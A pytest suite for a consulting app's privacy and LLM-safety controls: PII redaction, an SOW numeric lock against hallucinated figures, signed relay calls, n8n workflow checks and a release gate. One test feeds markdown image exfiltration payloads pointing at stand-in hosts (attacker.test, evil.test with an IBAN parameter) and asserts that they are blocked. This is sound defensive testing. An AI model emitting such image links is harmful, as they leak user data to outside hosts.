from __future__ import annotations

import json
import uuid
from pathlib import Path
from unittest.mock import patch

import httpx
import pytest
from httpx import ASGITransport
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from app.api.deps import get_safe_gemini_client
from app.api.v1.endpoints.automation import _resolve_workflows_dir
from app.core.config import Settings, get_settings
from app.db.models.crm import BusinessProcess, Client
from app.db.models.immutable_report import AuditEvent, ImmutableExecReport
from app.db.models.llm_audit import LLMEgressAuditLog
from app.db.seed import seed_initial_data
from app.db.session import get_db
from app.infrastructure.llm import AsyncTokenBucketRateLimiter, SafeGeminiClient
from app.main import create_app
from app.privacy.egress_guard import EgressGuard
from app.privacy.engine import PIIAnonymizerEngine
from app.privacy.vault import ReversibleVaultService, VaultState
from app.services.circuit_breakers import evaluate_seven_circuit_breakers
from app.services.process_generator import run_copilot_query
from app.services.sow_guard import apply_sow_numeric_lock, build_sow_placeholder_map
from tests.conftest import FakeGeminiTransport


def _build_test_app(
    db_session: AsyncSession,
    settings: Settings,
    safe_gemini: SafeGeminiClient,
):
    app = create_app()

    async def _override_db():
        yield db_session

    app.dependency_overrides[get_db] = _override_db
    app.dependency_overrides[get_settings] = lambda: settings
    app.dependency_overrides[get_safe_gemini_client] = lambda: safe_gemini
    return app


async def test_a1_intake_file_auto_create_process_no_typeerror(
    db_session: AsyncSession,
    test_settings: Settings,
    pii_engine: PIIAnonymizerEngine,
    vault_service: ReversibleVaultService,
    egress_guard: EgressGuard,
    tmp_path: Path,
) -> None:
    """A1: POST /ingestion/intake-file with auto_create_process=True must succeed (201) and build graph analysis."""
    await seed_initial_data(db_session)
    scoped_settings = test_settings.model_copy(
        update={
            "shared_intake_dir": str(tmp_path),
        }
    )
    fake_transport = FakeGeminiTransport(response_template="{}")
    safe_gemini = SafeGeminiClient(
        settings=scoped_settings,
        pii_engine=pii_engine,
        vault_service=vault_service,
        egress_guard=egress_guard,
        rate_limiter=AsyncTokenBucketRateLimiter(max_rpm=20, max_rpd=200),
        transport=fake_transport,
    )
    app = _build_test_app(db_session, scoped_settings, safe_gemini)

    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        clients = (await client.get("/api/v1/clients")).json()
        cid = clients[0]["id"]
        inbox = tmp_path / cid
        inbox.mkdir()
        (inbox / "discovery_call.txt").write_text(
            "Entrevista operativa: recibimos 320 pedidos al mes por Email y WhatsApp. "
            "Tardamos 25 minutos en copiar datos manualmente a Excel y SAP con 8% de errores.",
            encoding="utf-8",
        )
        before_procs = (await client.get(f"/api/v1/processes?client_id={cid}")).json()

        resp = await client.post(
            "/api/v1/ingestion/intake-file",
            json={
                "client_id": cid,
                "filename": f"{cid}/discovery_call.txt",
                "use_llm": False,
                "auto_create_process": True,
            },
        )
        assert resp.status_code == 201, resp.text
        before_ids = {p["id"] for p in before_procs}
        after_procs = (await client.get(f"/api/v1/processes?client_id={cid}")).json()
        assert len(after_procs) == len(before_procs) + 1
        created_proc = next(p for p in after_procs if p["id"] not in before_ids)
        assert created_proc["last_analysis"] is not None
        assert "vsm_summary" in created_proc["last_analysis"]


async def test_a2_sow_numeric_lock_preview_rejection_and_dedicated_endpoint(
    db_session: AsyncSession,
    test_settings: Settings,
    pii_engine: PIIAnonymizerEngine,
    vault_service: ReversibleVaultService,
    egress_guard: EgressGuard,
) -> None:
    """A2: Numeric lock blocks hallucinated numbers/images, logs llm_rejected, and previews pending_review."""
    await seed_initial_data(db_session)

    # 1. Unit verification of apply_sow_numeric_lock
    summary = {
        "total_annual_hard_savings": 24000.0,
        "net_annual_savings": 22500.0,
        "npv_3yr": 55000.0,
        "total_implementation_cost": 10000.0,
        "blended_payback_months": 5.3,
        "total_monthly_hours_saved": 45.0,
        "quick_wins_count": 3,
    }
    meth_eval = {
        "opi_p": {"score": 62.5},
        "methodologies": {
            "sigma_copq": {"sigma_level": 3.4, "dpmo": 28000},
            "pfmea": {"max_rpn": 64},
        },
    }
    placeholders, allowed = build_sow_placeholder_map(
        summary=summary, meth_eval=meth_eval, retainer=1500.0, currency="EUR"
    )
    ok_md, ok_err = apply_sow_numeric_lock(
        "## Executive Narrative\nThis transformation unlocks {{ANNUAL_SAVINGS}} "
        "with {{NPV_3YR}} NPV and payback in {{PAYBACK}} under {{OPI_P}} baseline.",
        placeholders=placeholders,
        allowed_numbers=allowed,
        deterministic_appendix_md="# Deterministic Appendix",
    )
    assert ok_md is not None and ok_err == []
    assert "24,000.00 EUR" in ok_md and "55,000.00 EUR" in ok_md

    bad_md, bad_err = apply_sow_numeric_lock(
        "## Executive Narrative\nWe guarantee 999,500 EUR in year-one savings and 87% reduction!",
        placeholders=placeholders,
        allowed_numbers=allowed,
        deterministic_appendix_md="# Deterministic Appendix",
    )
    assert bad_md is None
    assert len(bad_err) >= 1

    img_md, img_err = apply_sow_numeric_lock(
        "## Executive Narrative\nGood prose ![exfil](https://attacker.test/leak?d=1) {{ANNUAL_SAVINGS}}",
        placeholders=placeholders,
        allowed_numbers=allowed,
        deterministic_appendix_md="# Deterministic Appendix",
    )
    assert img_md is None
    assert "blocked_external_markdown_image" in img_err

    # 2. Dedicated /sow/draft-narrative + /sow/preview (pending_review) + llm_rejected audit log
    fake_transport = FakeGeminiTransport(
        response_template="## Business Imperative\nUnlock {{ANNUAL_SAVINGS}} and {{NPV_3YR}} safely."
    )
    safe_gemini = SafeGeminiClient(
        settings=test_settings,
        pii_engine=pii_engine,
        vault_service=vault_service,
        egress_guard=egress_guard,
        rate_limiter=AsyncTokenBucketRateLimiter(max_rpm=20, max_rpd=200),
        transport=fake_transport,
    )
    app = _build_test_app(db_session, test_settings, safe_gemini)

    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        draft_resp = await client.post(
            "/api/v1/automation/sow/draft-narrative",
            json={
                "sow_brief": "Logistics SME invoice intake bottleneck for Acme Logistics.",
                "client_blocklist": ["Acme Logistics"],
                "placeholders": ["{{ANNUAL_SAVINGS}}", "{{NPV_3YR}}"],
            },
        )
        assert draft_resp.status_code == 200, draft_resp.text
        draft_body = draft_resp.json()
        assert "{{ANNUAL_SAVINGS}}" in draft_body["drafted_prose"]
        assert draft_body["audit_log_id"] is not None

        procs = (await client.get("/api/v1/processes")).json()
        proc_id = procs[0]["id"]
        before_reports = len((await db_session.execute(select(ImmutableExecReport))).scalars().all())

        # Simulate WF-F1 returning a hallucinated currency figure -> preview must REJECT it & not seal
        class _FakeWfResp:
            status_code = 200

            def json(self):
                return {
                    "drafted_prose": "This SOW guarantees 888,777 EUR in instant savings!",
                    "llm_used": True,
                }

        orig_post = httpx.AsyncClient.post

        async def _selective_post(self_client, url, *args, **kwargs):
            if "nexus-sow-drafter" in str(url):
                return _FakeWfResp()
            return await orig_post(self_client, url, *args, **kwargs)

        with patch("httpx.AsyncClient.post", new=_selective_post):
            prev_resp = await client.post(
                "/api/v1/automation/sow/preview",
                json={
                    "process_id": proc_id,
                    "consultant_hourly_cost": 65.0,
                    "scenario_multiplier": 1.0,
                    "use_n8n_workflow": True,
                },
            )
        assert prev_resp.status_code == 200, prev_resp.text
        prev = prev_resp.json()
        assert prev["status"] == "pending_review"
        assert prev["llm_rejected"] is True
        assert prev["llm_narrative_used"] is False
        assert "888,777" not in prev["content_markdown"]
        after_preview_reports = len(
            (await db_session.execute(select(ImmutableExecReport))).scalars().all()
        )
        assert after_preview_reports == before_reports

        rejected_events = (
            await db_session.execute(select(AuditEvent).where(AuditEvent.action == "llm_rejected"))
        ).scalars().all()
        assert len(rejected_events) >= 1

        # Sealing reviewed markdown blocks external images (400) and seals clean reviewed text (200)
        bad_seal = await client.post(
            "/api/v1/automation/sow/dispatch",
            json={
                "process_id": proc_id,
                "approved_markdown": "# SOW\n![leak](https://evil.test/?d=IBAN)",
            },
        )
        assert bad_seal.status_code == 400

        ok_seal = await client.post(
            "/api/v1/automation/sow/dispatch",
            json={
                "process_id": proc_id,
                "approved_markdown": prev["content_markdown"],
                "use_n8n_workflow": False,
            },
        )
        assert ok_seal.status_code == 200, ok_seal.text
        assert len(ok_seal.json()["snapshot_hash"]) == 64


async def test_a4_redacted_processes_agent_chat_and_session_isolation(
    db_session: AsyncSession,
    test_settings: Settings,
    pii_engine: PIIAnonymizerEngine,
    vault_service: ReversibleVaultService,
    egress_guard: EgressGuard,
) -> None:
    """A4: /processes?redacted=true strips client PII, /privacy/agent-chat uses SafeGeminiClient, and session_id is user+client scoped."""
    await seed_initial_data(db_session)
    fake_transport = FakeGeminiTransport(
        response_template="Grounded audit for [CLIENT_TERM_1]: reduce rework loops."
    )
    safe_gemini = SafeGeminiClient(
        settings=test_settings,
        pii_engine=pii_engine,
        vault_service=vault_service,
        egress_guard=egress_guard,
        rate_limiter=AsyncTokenBucketRateLimiter(max_rpm=20, max_rpd=200),
        transport=fake_transport,
    )
    app = _build_test_app(db_session, test_settings, safe_gemini)

    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        clients = (await client.get("/api/v1/clients")).json()
        c0 = clients[0]
        cid = c0["id"]
        cname = c0["name"]

        # Create a process whose description embeds raw client name + email
        create_p = await client.post(
            "/api/v1/processes",
            json={
                "client_id": cid,
                "name": f"Invoice Flow for {cname}",
                "department": "Finance",
                "description": f"Designed for {cname}, owner maria.lopez@secret-client.example",
                "status": "as_is",
                "volume_per_month": 200,
                "avg_process_time_min": 20.0,
                "avg_wait_time_min": 15.0,
                "error_rate_pct": 5.0,
                "hourly_rate": 35.0,
                "graph_nodes": [
                    {"id": "n1", "name": f"Approve for {cname}", "type": "service", "role_lane": "CFO"}
                ],
                "graph_edges": [],
            },
        )
        assert create_p.status_code == 201

        # redacted=true without client_id must return 400
        bad_red = await client.get("/api/v1/processes?redacted=true")
        assert bad_red.status_code == 400

        # redacted=true WITH client_id must strip raw client name & email
        ok_red = await client.get(f"/api/v1/processes?client_id={cid}&redacted=true")
        assert ok_red.status_code == 200
        blob = json.dumps(ok_red.json())
        assert cname not in blob
        assert "maria.lopez@secret-client.example" not in blob

        # /privacy/agent-chat routes through SafeGeminiClient, never leaks raw client name to transport, and logs audit
        chat_resp = await client.post(
            "/api/v1/privacy/agent-chat",
            json={
                "query": f"What is the biggest bottleneck for {cname}?",
                "client_id": cid,
                "session_id": f"copilot-userA-{cid}",
            },
        )
        assert chat_resp.status_code == 200, chat_resp.text
        chat_json = chat_resp.json()
        assert chat_json["egress_guard_passed"] is True
        assert fake_transport.call_count == 1
        assert cname not in (fake_transport.calls[0]["prompt"] or "")

        logs = (
            await db_session.execute(
                select(LLMEgressAuditLog).where(LLMEgressAuditLog.operation == "wf_d1_agent_chat")
            )
        ).scalars().all()
        assert len(logs) == 1

    # WF-D1 receives company and user separately in a signed relay request.
    res_no_cid = await run_copilot_query(
        db_session,
        query="Check bottlenecks",
        client_id=None,
        use_n8n_agent=True,
        user_id=None,
        actor_scope="consultant-alpha",
        safe_gemini=safe_gemini,
        settings=test_settings,
    )
    assert any(t["status"] == "skipped_missing_client_id" for t in res_no_cid["agent_trace"])

    captured_payloads: list[dict] = []

    async def _fake_post(_self, url, **kwargs):
        body = kwargs["content"]
        captured_payloads.append(json.loads(body))
        assert kwargs["headers"]["X-Nexus-Signature"].startswith("sha256=")
        return httpx.Response(200, json={"copilot": {
            "mode": "gemini_pii_redacted",
            "answer_markdown": "WF-D1 verified answer [S1]",
            "citations": [{"source_id": "S1"}],
            "pii_redacted_counts": {},
            "llm_audit_log_id": None,
        }}, request=httpx.Request("POST", url))

    uid_a = uuid.uuid4()
    uid_b = uuid.uuid4()
    c_row = (await db_session.execute(select(Client).limit(1))).scalar_one()
    relay_settings = test_settings.model_copy(update={"nexus_webhook_secret": "synthetic-relay-secret"})
    with patch("httpx.AsyncClient.post", new=_fake_post):
        result = await run_copilot_query(
            db_session,
            query="Status check",
            client_id=c_row.id,
            use_n8n_agent=True,
            user_id=uid_a,
            safe_gemini=safe_gemini,
            settings=relay_settings,
        )
        await run_copilot_query(
            db_session,
            query="Status check",
            client_id=c_row.id,
            use_n8n_agent=True,
            user_id=uid_b,
            safe_gemini=safe_gemini,
            settings=relay_settings,
        )
    assert result["citations"] == [{"source_id": "S1"}]
    assert len(captured_payloads) == 2
    assert captured_payloads[0]["user_id"] == str(uid_a)
    assert captured_payloads[1]["user_id"] == str(uid_b)
    assert all(request["client_id"] == str(c_row.id) for request in captured_payloads)

    async def unavailable(_self, url, **_kwargs):
        return httpx.Response(503, request=httpx.Request("POST", url))

    with patch("httpx.AsyncClient.post", new=unavailable):
        fallback = await run_copilot_query(
            db_session, query="Status check", client_id=c_row.id, use_n8n_agent=True,
            user_id=uid_a, safe_gemini=None, settings=relay_settings,
        )
    assert fallback["answer_markdown"]
    assert fallback["agent_trace"][0]["status"] == "fallback"


async def test_a5_pii_vault_placeholder_collision_prevented(
    pii_engine: PIIAnonymizerEngine,
) -> None:
    """A5: Pre-existing RAG tag [PERSON_1] must NOT collide with newly detected entities in a fresh vault."""
    vault = VaultState()
    mixed_text = (
        "RAG evidence says [PERSON_1] approved invoice #42, while today "
        "Carlos Mendoza (carlos.mendoza@ejemplo.es) reported a delay."
    )
    res = await pii_engine.redact(mixed_text, vault_state=vault, language="es")

    # Foreign [PERSON_1] stays untouched and is NOT in this call's vault
    assert "[PERSON_1]" in res.redacted_text
    assert "[PERSON_1]" not in vault.placeholder_to_raw
    # Newly detected email/person gets index >= 2 (if PERSON detected) and never overwrites [PERSON_1]
    assert "carlos.mendoza@ejemplo.es" not in res.redacted_text

    rehydrated = vault.rehydrate(res.redacted_text)
    assert "[PERSON_1]" in rehydrated
    assert "carlos.mendoza@ejemplo.es" in rehydrated
    if "Carlos Mendoza" not in res.redacted_text:
        assert "Carlos Mendoza" in rehydrated
        assert "[PERSON_2]" in res.redacted_text


def test_a6_a7_n8n_workflows_hardening_invariants(test_settings: Settings) -> None:
    """A6 & A7: Verify WF-A1..WF-G1 JSON invariants (watchdog, halted severity, fail-closed, no API key leak)."""
    wf_dir = _resolve_workflows_dir(test_settings)
    files = {p.name.split("_")[0].upper(): p for p in sorted(wf_dir.glob("*.json"))}
    assert {"WF-A1", "WF-B1", "WF-C1", "WF-D1", "WF-E1", "WF-F1", "WF-G1"}.issubset(files.keys())

    for key, path in files.items():
        raw_text = path.read_text(encoding="utf-8")
        data = json.loads(raw_text)
        assert data.get("active") is False, f"{key} must default to active=false"
        http_nodes = [n for n in data["nodes"] if n["type"] == "n8n-nodes-base.httpRequest"]
        for hn in http_nodes:
            if hn["parameters"].get("url", "").endswith("/privacy/copilot-relay"):
                # The caller already falls back. Repeating the relay can repeat a Gemini call.
                assert not hn.get("retryOnFail")
                continue
            assert hn.get("retryOnFail") is True, f"{key}/{hn['name']} missing retryOnFail"

    # WF-B1 severity + backend outage direct bypass
    b1_text = files["WF-B1"].read_text(encoding="utf-8")
    assert "overallStatus === 'halted'" in b1_text
    assert "backendDown" in b1_text
    assert "WAR_ROOM_WEBHOOK_URL" in b1_text

    # WF-G1 global error watchdog
    g1_data = json.loads(files["WF-G1"].read_text(encoding="utf-8"))
    assert any(n["type"] == "n8n-nodes-base.errorTrigger" for n in g1_data["nodes"])

    # WF-D1 closes Gemini PII bypass
    d1_text = files["WF-D1"].read_text(encoding="utf-8")
    assert "lmChatGoogleGemini" not in d1_text
    assert "/api/v1/privacy/copilot-relay" in d1_text
    assert "crypto.timingSafeEqual(" in d1_text
    assert '"saveDataSuccessExecution": "none"' in d1_text
    assert "nexus-agent-default" not in d1_text

    # WF-E1 never propagates X-N8N-API-Key into execution item data
    e1_text = files["WF-E1"].read_text(encoding="utf-8")
    assert "n8n_api_key" not in e1_text
    assert "X-N8N-API-Key" not in e1_text

    # WF-F1 uses dedicated SOW endpoint (not /privacy/test-gemini)
    f1_text = files["WF-F1"].read_text(encoding="utf-8")
    assert "/api/v1/automation/sow/draft-narrative" in f1_text
    assert "/privacy/test-gemini" not in f1_text

    # Fail-closed constant-time auth on all webhook-triggered workflows
    for wh_key in ("WF-C1", "WF-E1", "WF-F1"):
        txt = files[wh_key].read_text(encoding="utf-8")
        assert "timingSafeEqualStr" in txt, f"{wh_key} missing timing-safe secret check"
        assert "fail-closed" in txt, f"{wh_key} missing fail-closed rejection"


async def test_a9_a10_llm_atomic_rollback_provenance_and_unmeasured_breakers(
    db_session: AsyncSession,
    test_settings: Settings,
    pii_engine: PIIAnonymizerEngine,
    vault_service: ReversibleVaultService,
    egress_guard: EgressGuard,
) -> None:
    """A9 & A10: Malformed Gemini duration rolls back atomically; defaults marked in provenance; CB-6/7 unmeasured."""
    await seed_initial_data(db_session)

    malformed_llm_json = json.dumps(
        {
            "detected_systems": ["SAP", "Excel"],
            "pain_points": ["Manual copy-paste"],
            "volume_per_month": 500,
            "graph_nodes": [
                {"id": "n1", "name": "Step A", "type": "service", "duration_min": "5 min", "wait_min": 10},
                {"id": "n2", "name": "Step B", "type": "database", "duration_min": 12, "wait_min": 5},
            ],
            "graph_edges": [{"source": "n1", "target": "n2", "edge_type": "data_flow"}],
        }
    )
    fake_transport = FakeGeminiTransport(response_template=malformed_llm_json)
    safe_gemini = SafeGeminiClient(
        settings=test_settings,
        pii_engine=pii_engine,
        vault_service=vault_service,
        egress_guard=egress_guard,
        rate_limiter=AsyncTokenBucketRateLimiter(max_rpm=20, max_rpd=200),
        transport=fake_transport,
    )
    app = _build_test_app(db_session, test_settings, safe_gemini)

    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        clients = (await client.get("/api/v1/clients")).json()
        cid = clients[0]["id"]

        # Note with NO volume mentioned -> provenance must label volume_per_month as default_estimate
        up = await client.post(
            "/api/v1/ingestion/upload",
            data={
                "client_id": cid,
                "text_content": (
                    "Nuestro equipo revisa facturas por correo y las pasa a un ERP manualmente "
                    "con frecuentes retrasos y aprobaciones pendientes."
                ),
                "use_llm": "true",
            },
        )
        assert up.status_code == 201, up.text
        doc = up.json()
        profile = doc["extracted_profile"]
        # Atomic rollback: malformed "5 min" duration must revert cleanly to deterministic_local
        assert profile["extraction_mode"] == "deterministic_local"
        assert profile.get("llm_fallback_reason")
        assert len(profile["as_is_process_candidate"]["graph_nodes"]) >= 3
        assert "SAP" not in profile["business_context_profile"]["detected_systems"]
        prov = profile["business_context_profile"]["field_provenance"]
        assert prov["volume_per_month"] == "default_estimate"

    # A10: Circuit breakers CB-6 & CB-7 report unmeasured when no adoption/burn telemetry exists
    cb = await evaluate_seven_circuit_breakers(db_session)
    by_key = {b["id"]: b for b in cb["breakers"]}
    assert by_key["low_adoption"]["measured"] is False
    assert by_key["low_adoption"]["severity"] == "unmeasured"
    assert by_key["low_adoption"]["triggered"] is False
    assert by_key["resource_burnout"]["measured"] is False
    assert by_key["resource_burnout"]["severity"] == "unmeasured"
    assert by_key["resource_burnout"]["triggered"] is False


async def test_a12_server_side_release_gate_blocks_no_go_n8n_deploy(
    db_session: AsyncSession,
    test_settings: Settings,
    pii_engine: PIIAnonymizerEngine,
    vault_service: ReversibleVaultService,
    egress_guard: EgressGuard,
) -> None:
    """A12: Mandatory server-side ReleaseGate in NO_GO blocks promotion and /export/n8n with 409 Conflict."""
    await seed_initial_data(db_session)
    safe_gemini = SafeGeminiClient(
        settings=test_settings,
        pii_engine=pii_engine,
        vault_service=vault_service,
        egress_guard=egress_guard,
        rate_limiter=AsyncTokenBucketRateLimiter(max_rpm=20, max_rpd=200),
        transport=FakeGeminiTransport(),
    )
    app = _build_test_app(db_session, test_settings, safe_gemini)

    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        proc = (await db_session.execute(select(BusinessProcess).limit(1))).scalar_one()

        # 1. Create mandatory ReleaseGate with unevaluated required criterion -> server verdict = NO_GO
        gate_resp = await client.post(
            "/api/v1/releases",
            json={
                "client_id": str(proc.client_id),
                "process_id": str(proc.id),
                "name": "Production n8n Go/No-Go Gate",
                "version": "v1.0.0",
                "is_mandatory": True,
                "criteria": [
                    {
                        "name": "RGPD Zero-PII Firewall Verified",
                        "category": "security",
                        "required": True,
                        "result": "not_evaluated",
                    }
                ],
            },
        )
        assert gate_resp.status_code == 201, gate_resp.text
        gate = gate_resp.json()
        assert gate["go_no_go_result"] == "NO_GO"

        # 2. Promoting NO_GO gate to 'released' must fail with 409 Conflict
        blocked_promote = await client.put(
            f"/api/v1/releases/{gate['id']}/evaluate",
            json={"status": "released"},
        )
        assert blocked_promote.status_code == 409

        # 3. Deploying process to local n8n while mandatory gate is NO_GO must fail with 409 Conflict
        blocked_deploy = await client.post(
            f"/api/v1/processes/{proc.id}/export/n8n",
            json={"deploy_to_local_n8n": True},
        )
        assert blocked_deploy.status_code == 409

        # 4. Evaluate criterion as PASS -> server computes GO -> promotion & export succeed
        pass_resp = await client.put(
            f"/api/v1/releases/{gate['id']}/evaluate",
            json={
                "status": "released",
                "criteria": [
                    {
                        "name": "RGPD Zero-PII Firewall Verified",
                        "category": "security",
                        "required": True,
                        "result": "pass",
                        "evidence": "Verified by QA",
                    }
                ],
            },
        )
        assert pass_resp.status_code == 200, pass_resp.text
        assert pass_resp.json()["go_no_go_result"] == "GO"

        unblocked_deploy = await client.post(
            f"/api/v1/processes/{proc.id}/export/n8n",
            json={"deploy_to_local_n8n": True},
        )
        assert unblocked_deploy.status_code == 200


@pytest.mark.parametrize("ci_path", [".github/workflows/ci.yml"])
def test_a8_ci_pipeline_exists(ci_path: str) -> None:
    """A8: Verify GitHub Actions CI workflow exists in repository root when available."""
    repo_root = Path(__file__).resolve().parents[2]
    candidate = repo_root / ci_path
    if candidate.exists():
        content = candidate.read_text(encoding="utf-8")
        assert "ruff check app tests" in content
        assert "pytest" in content
        assert "npm run lint" in content
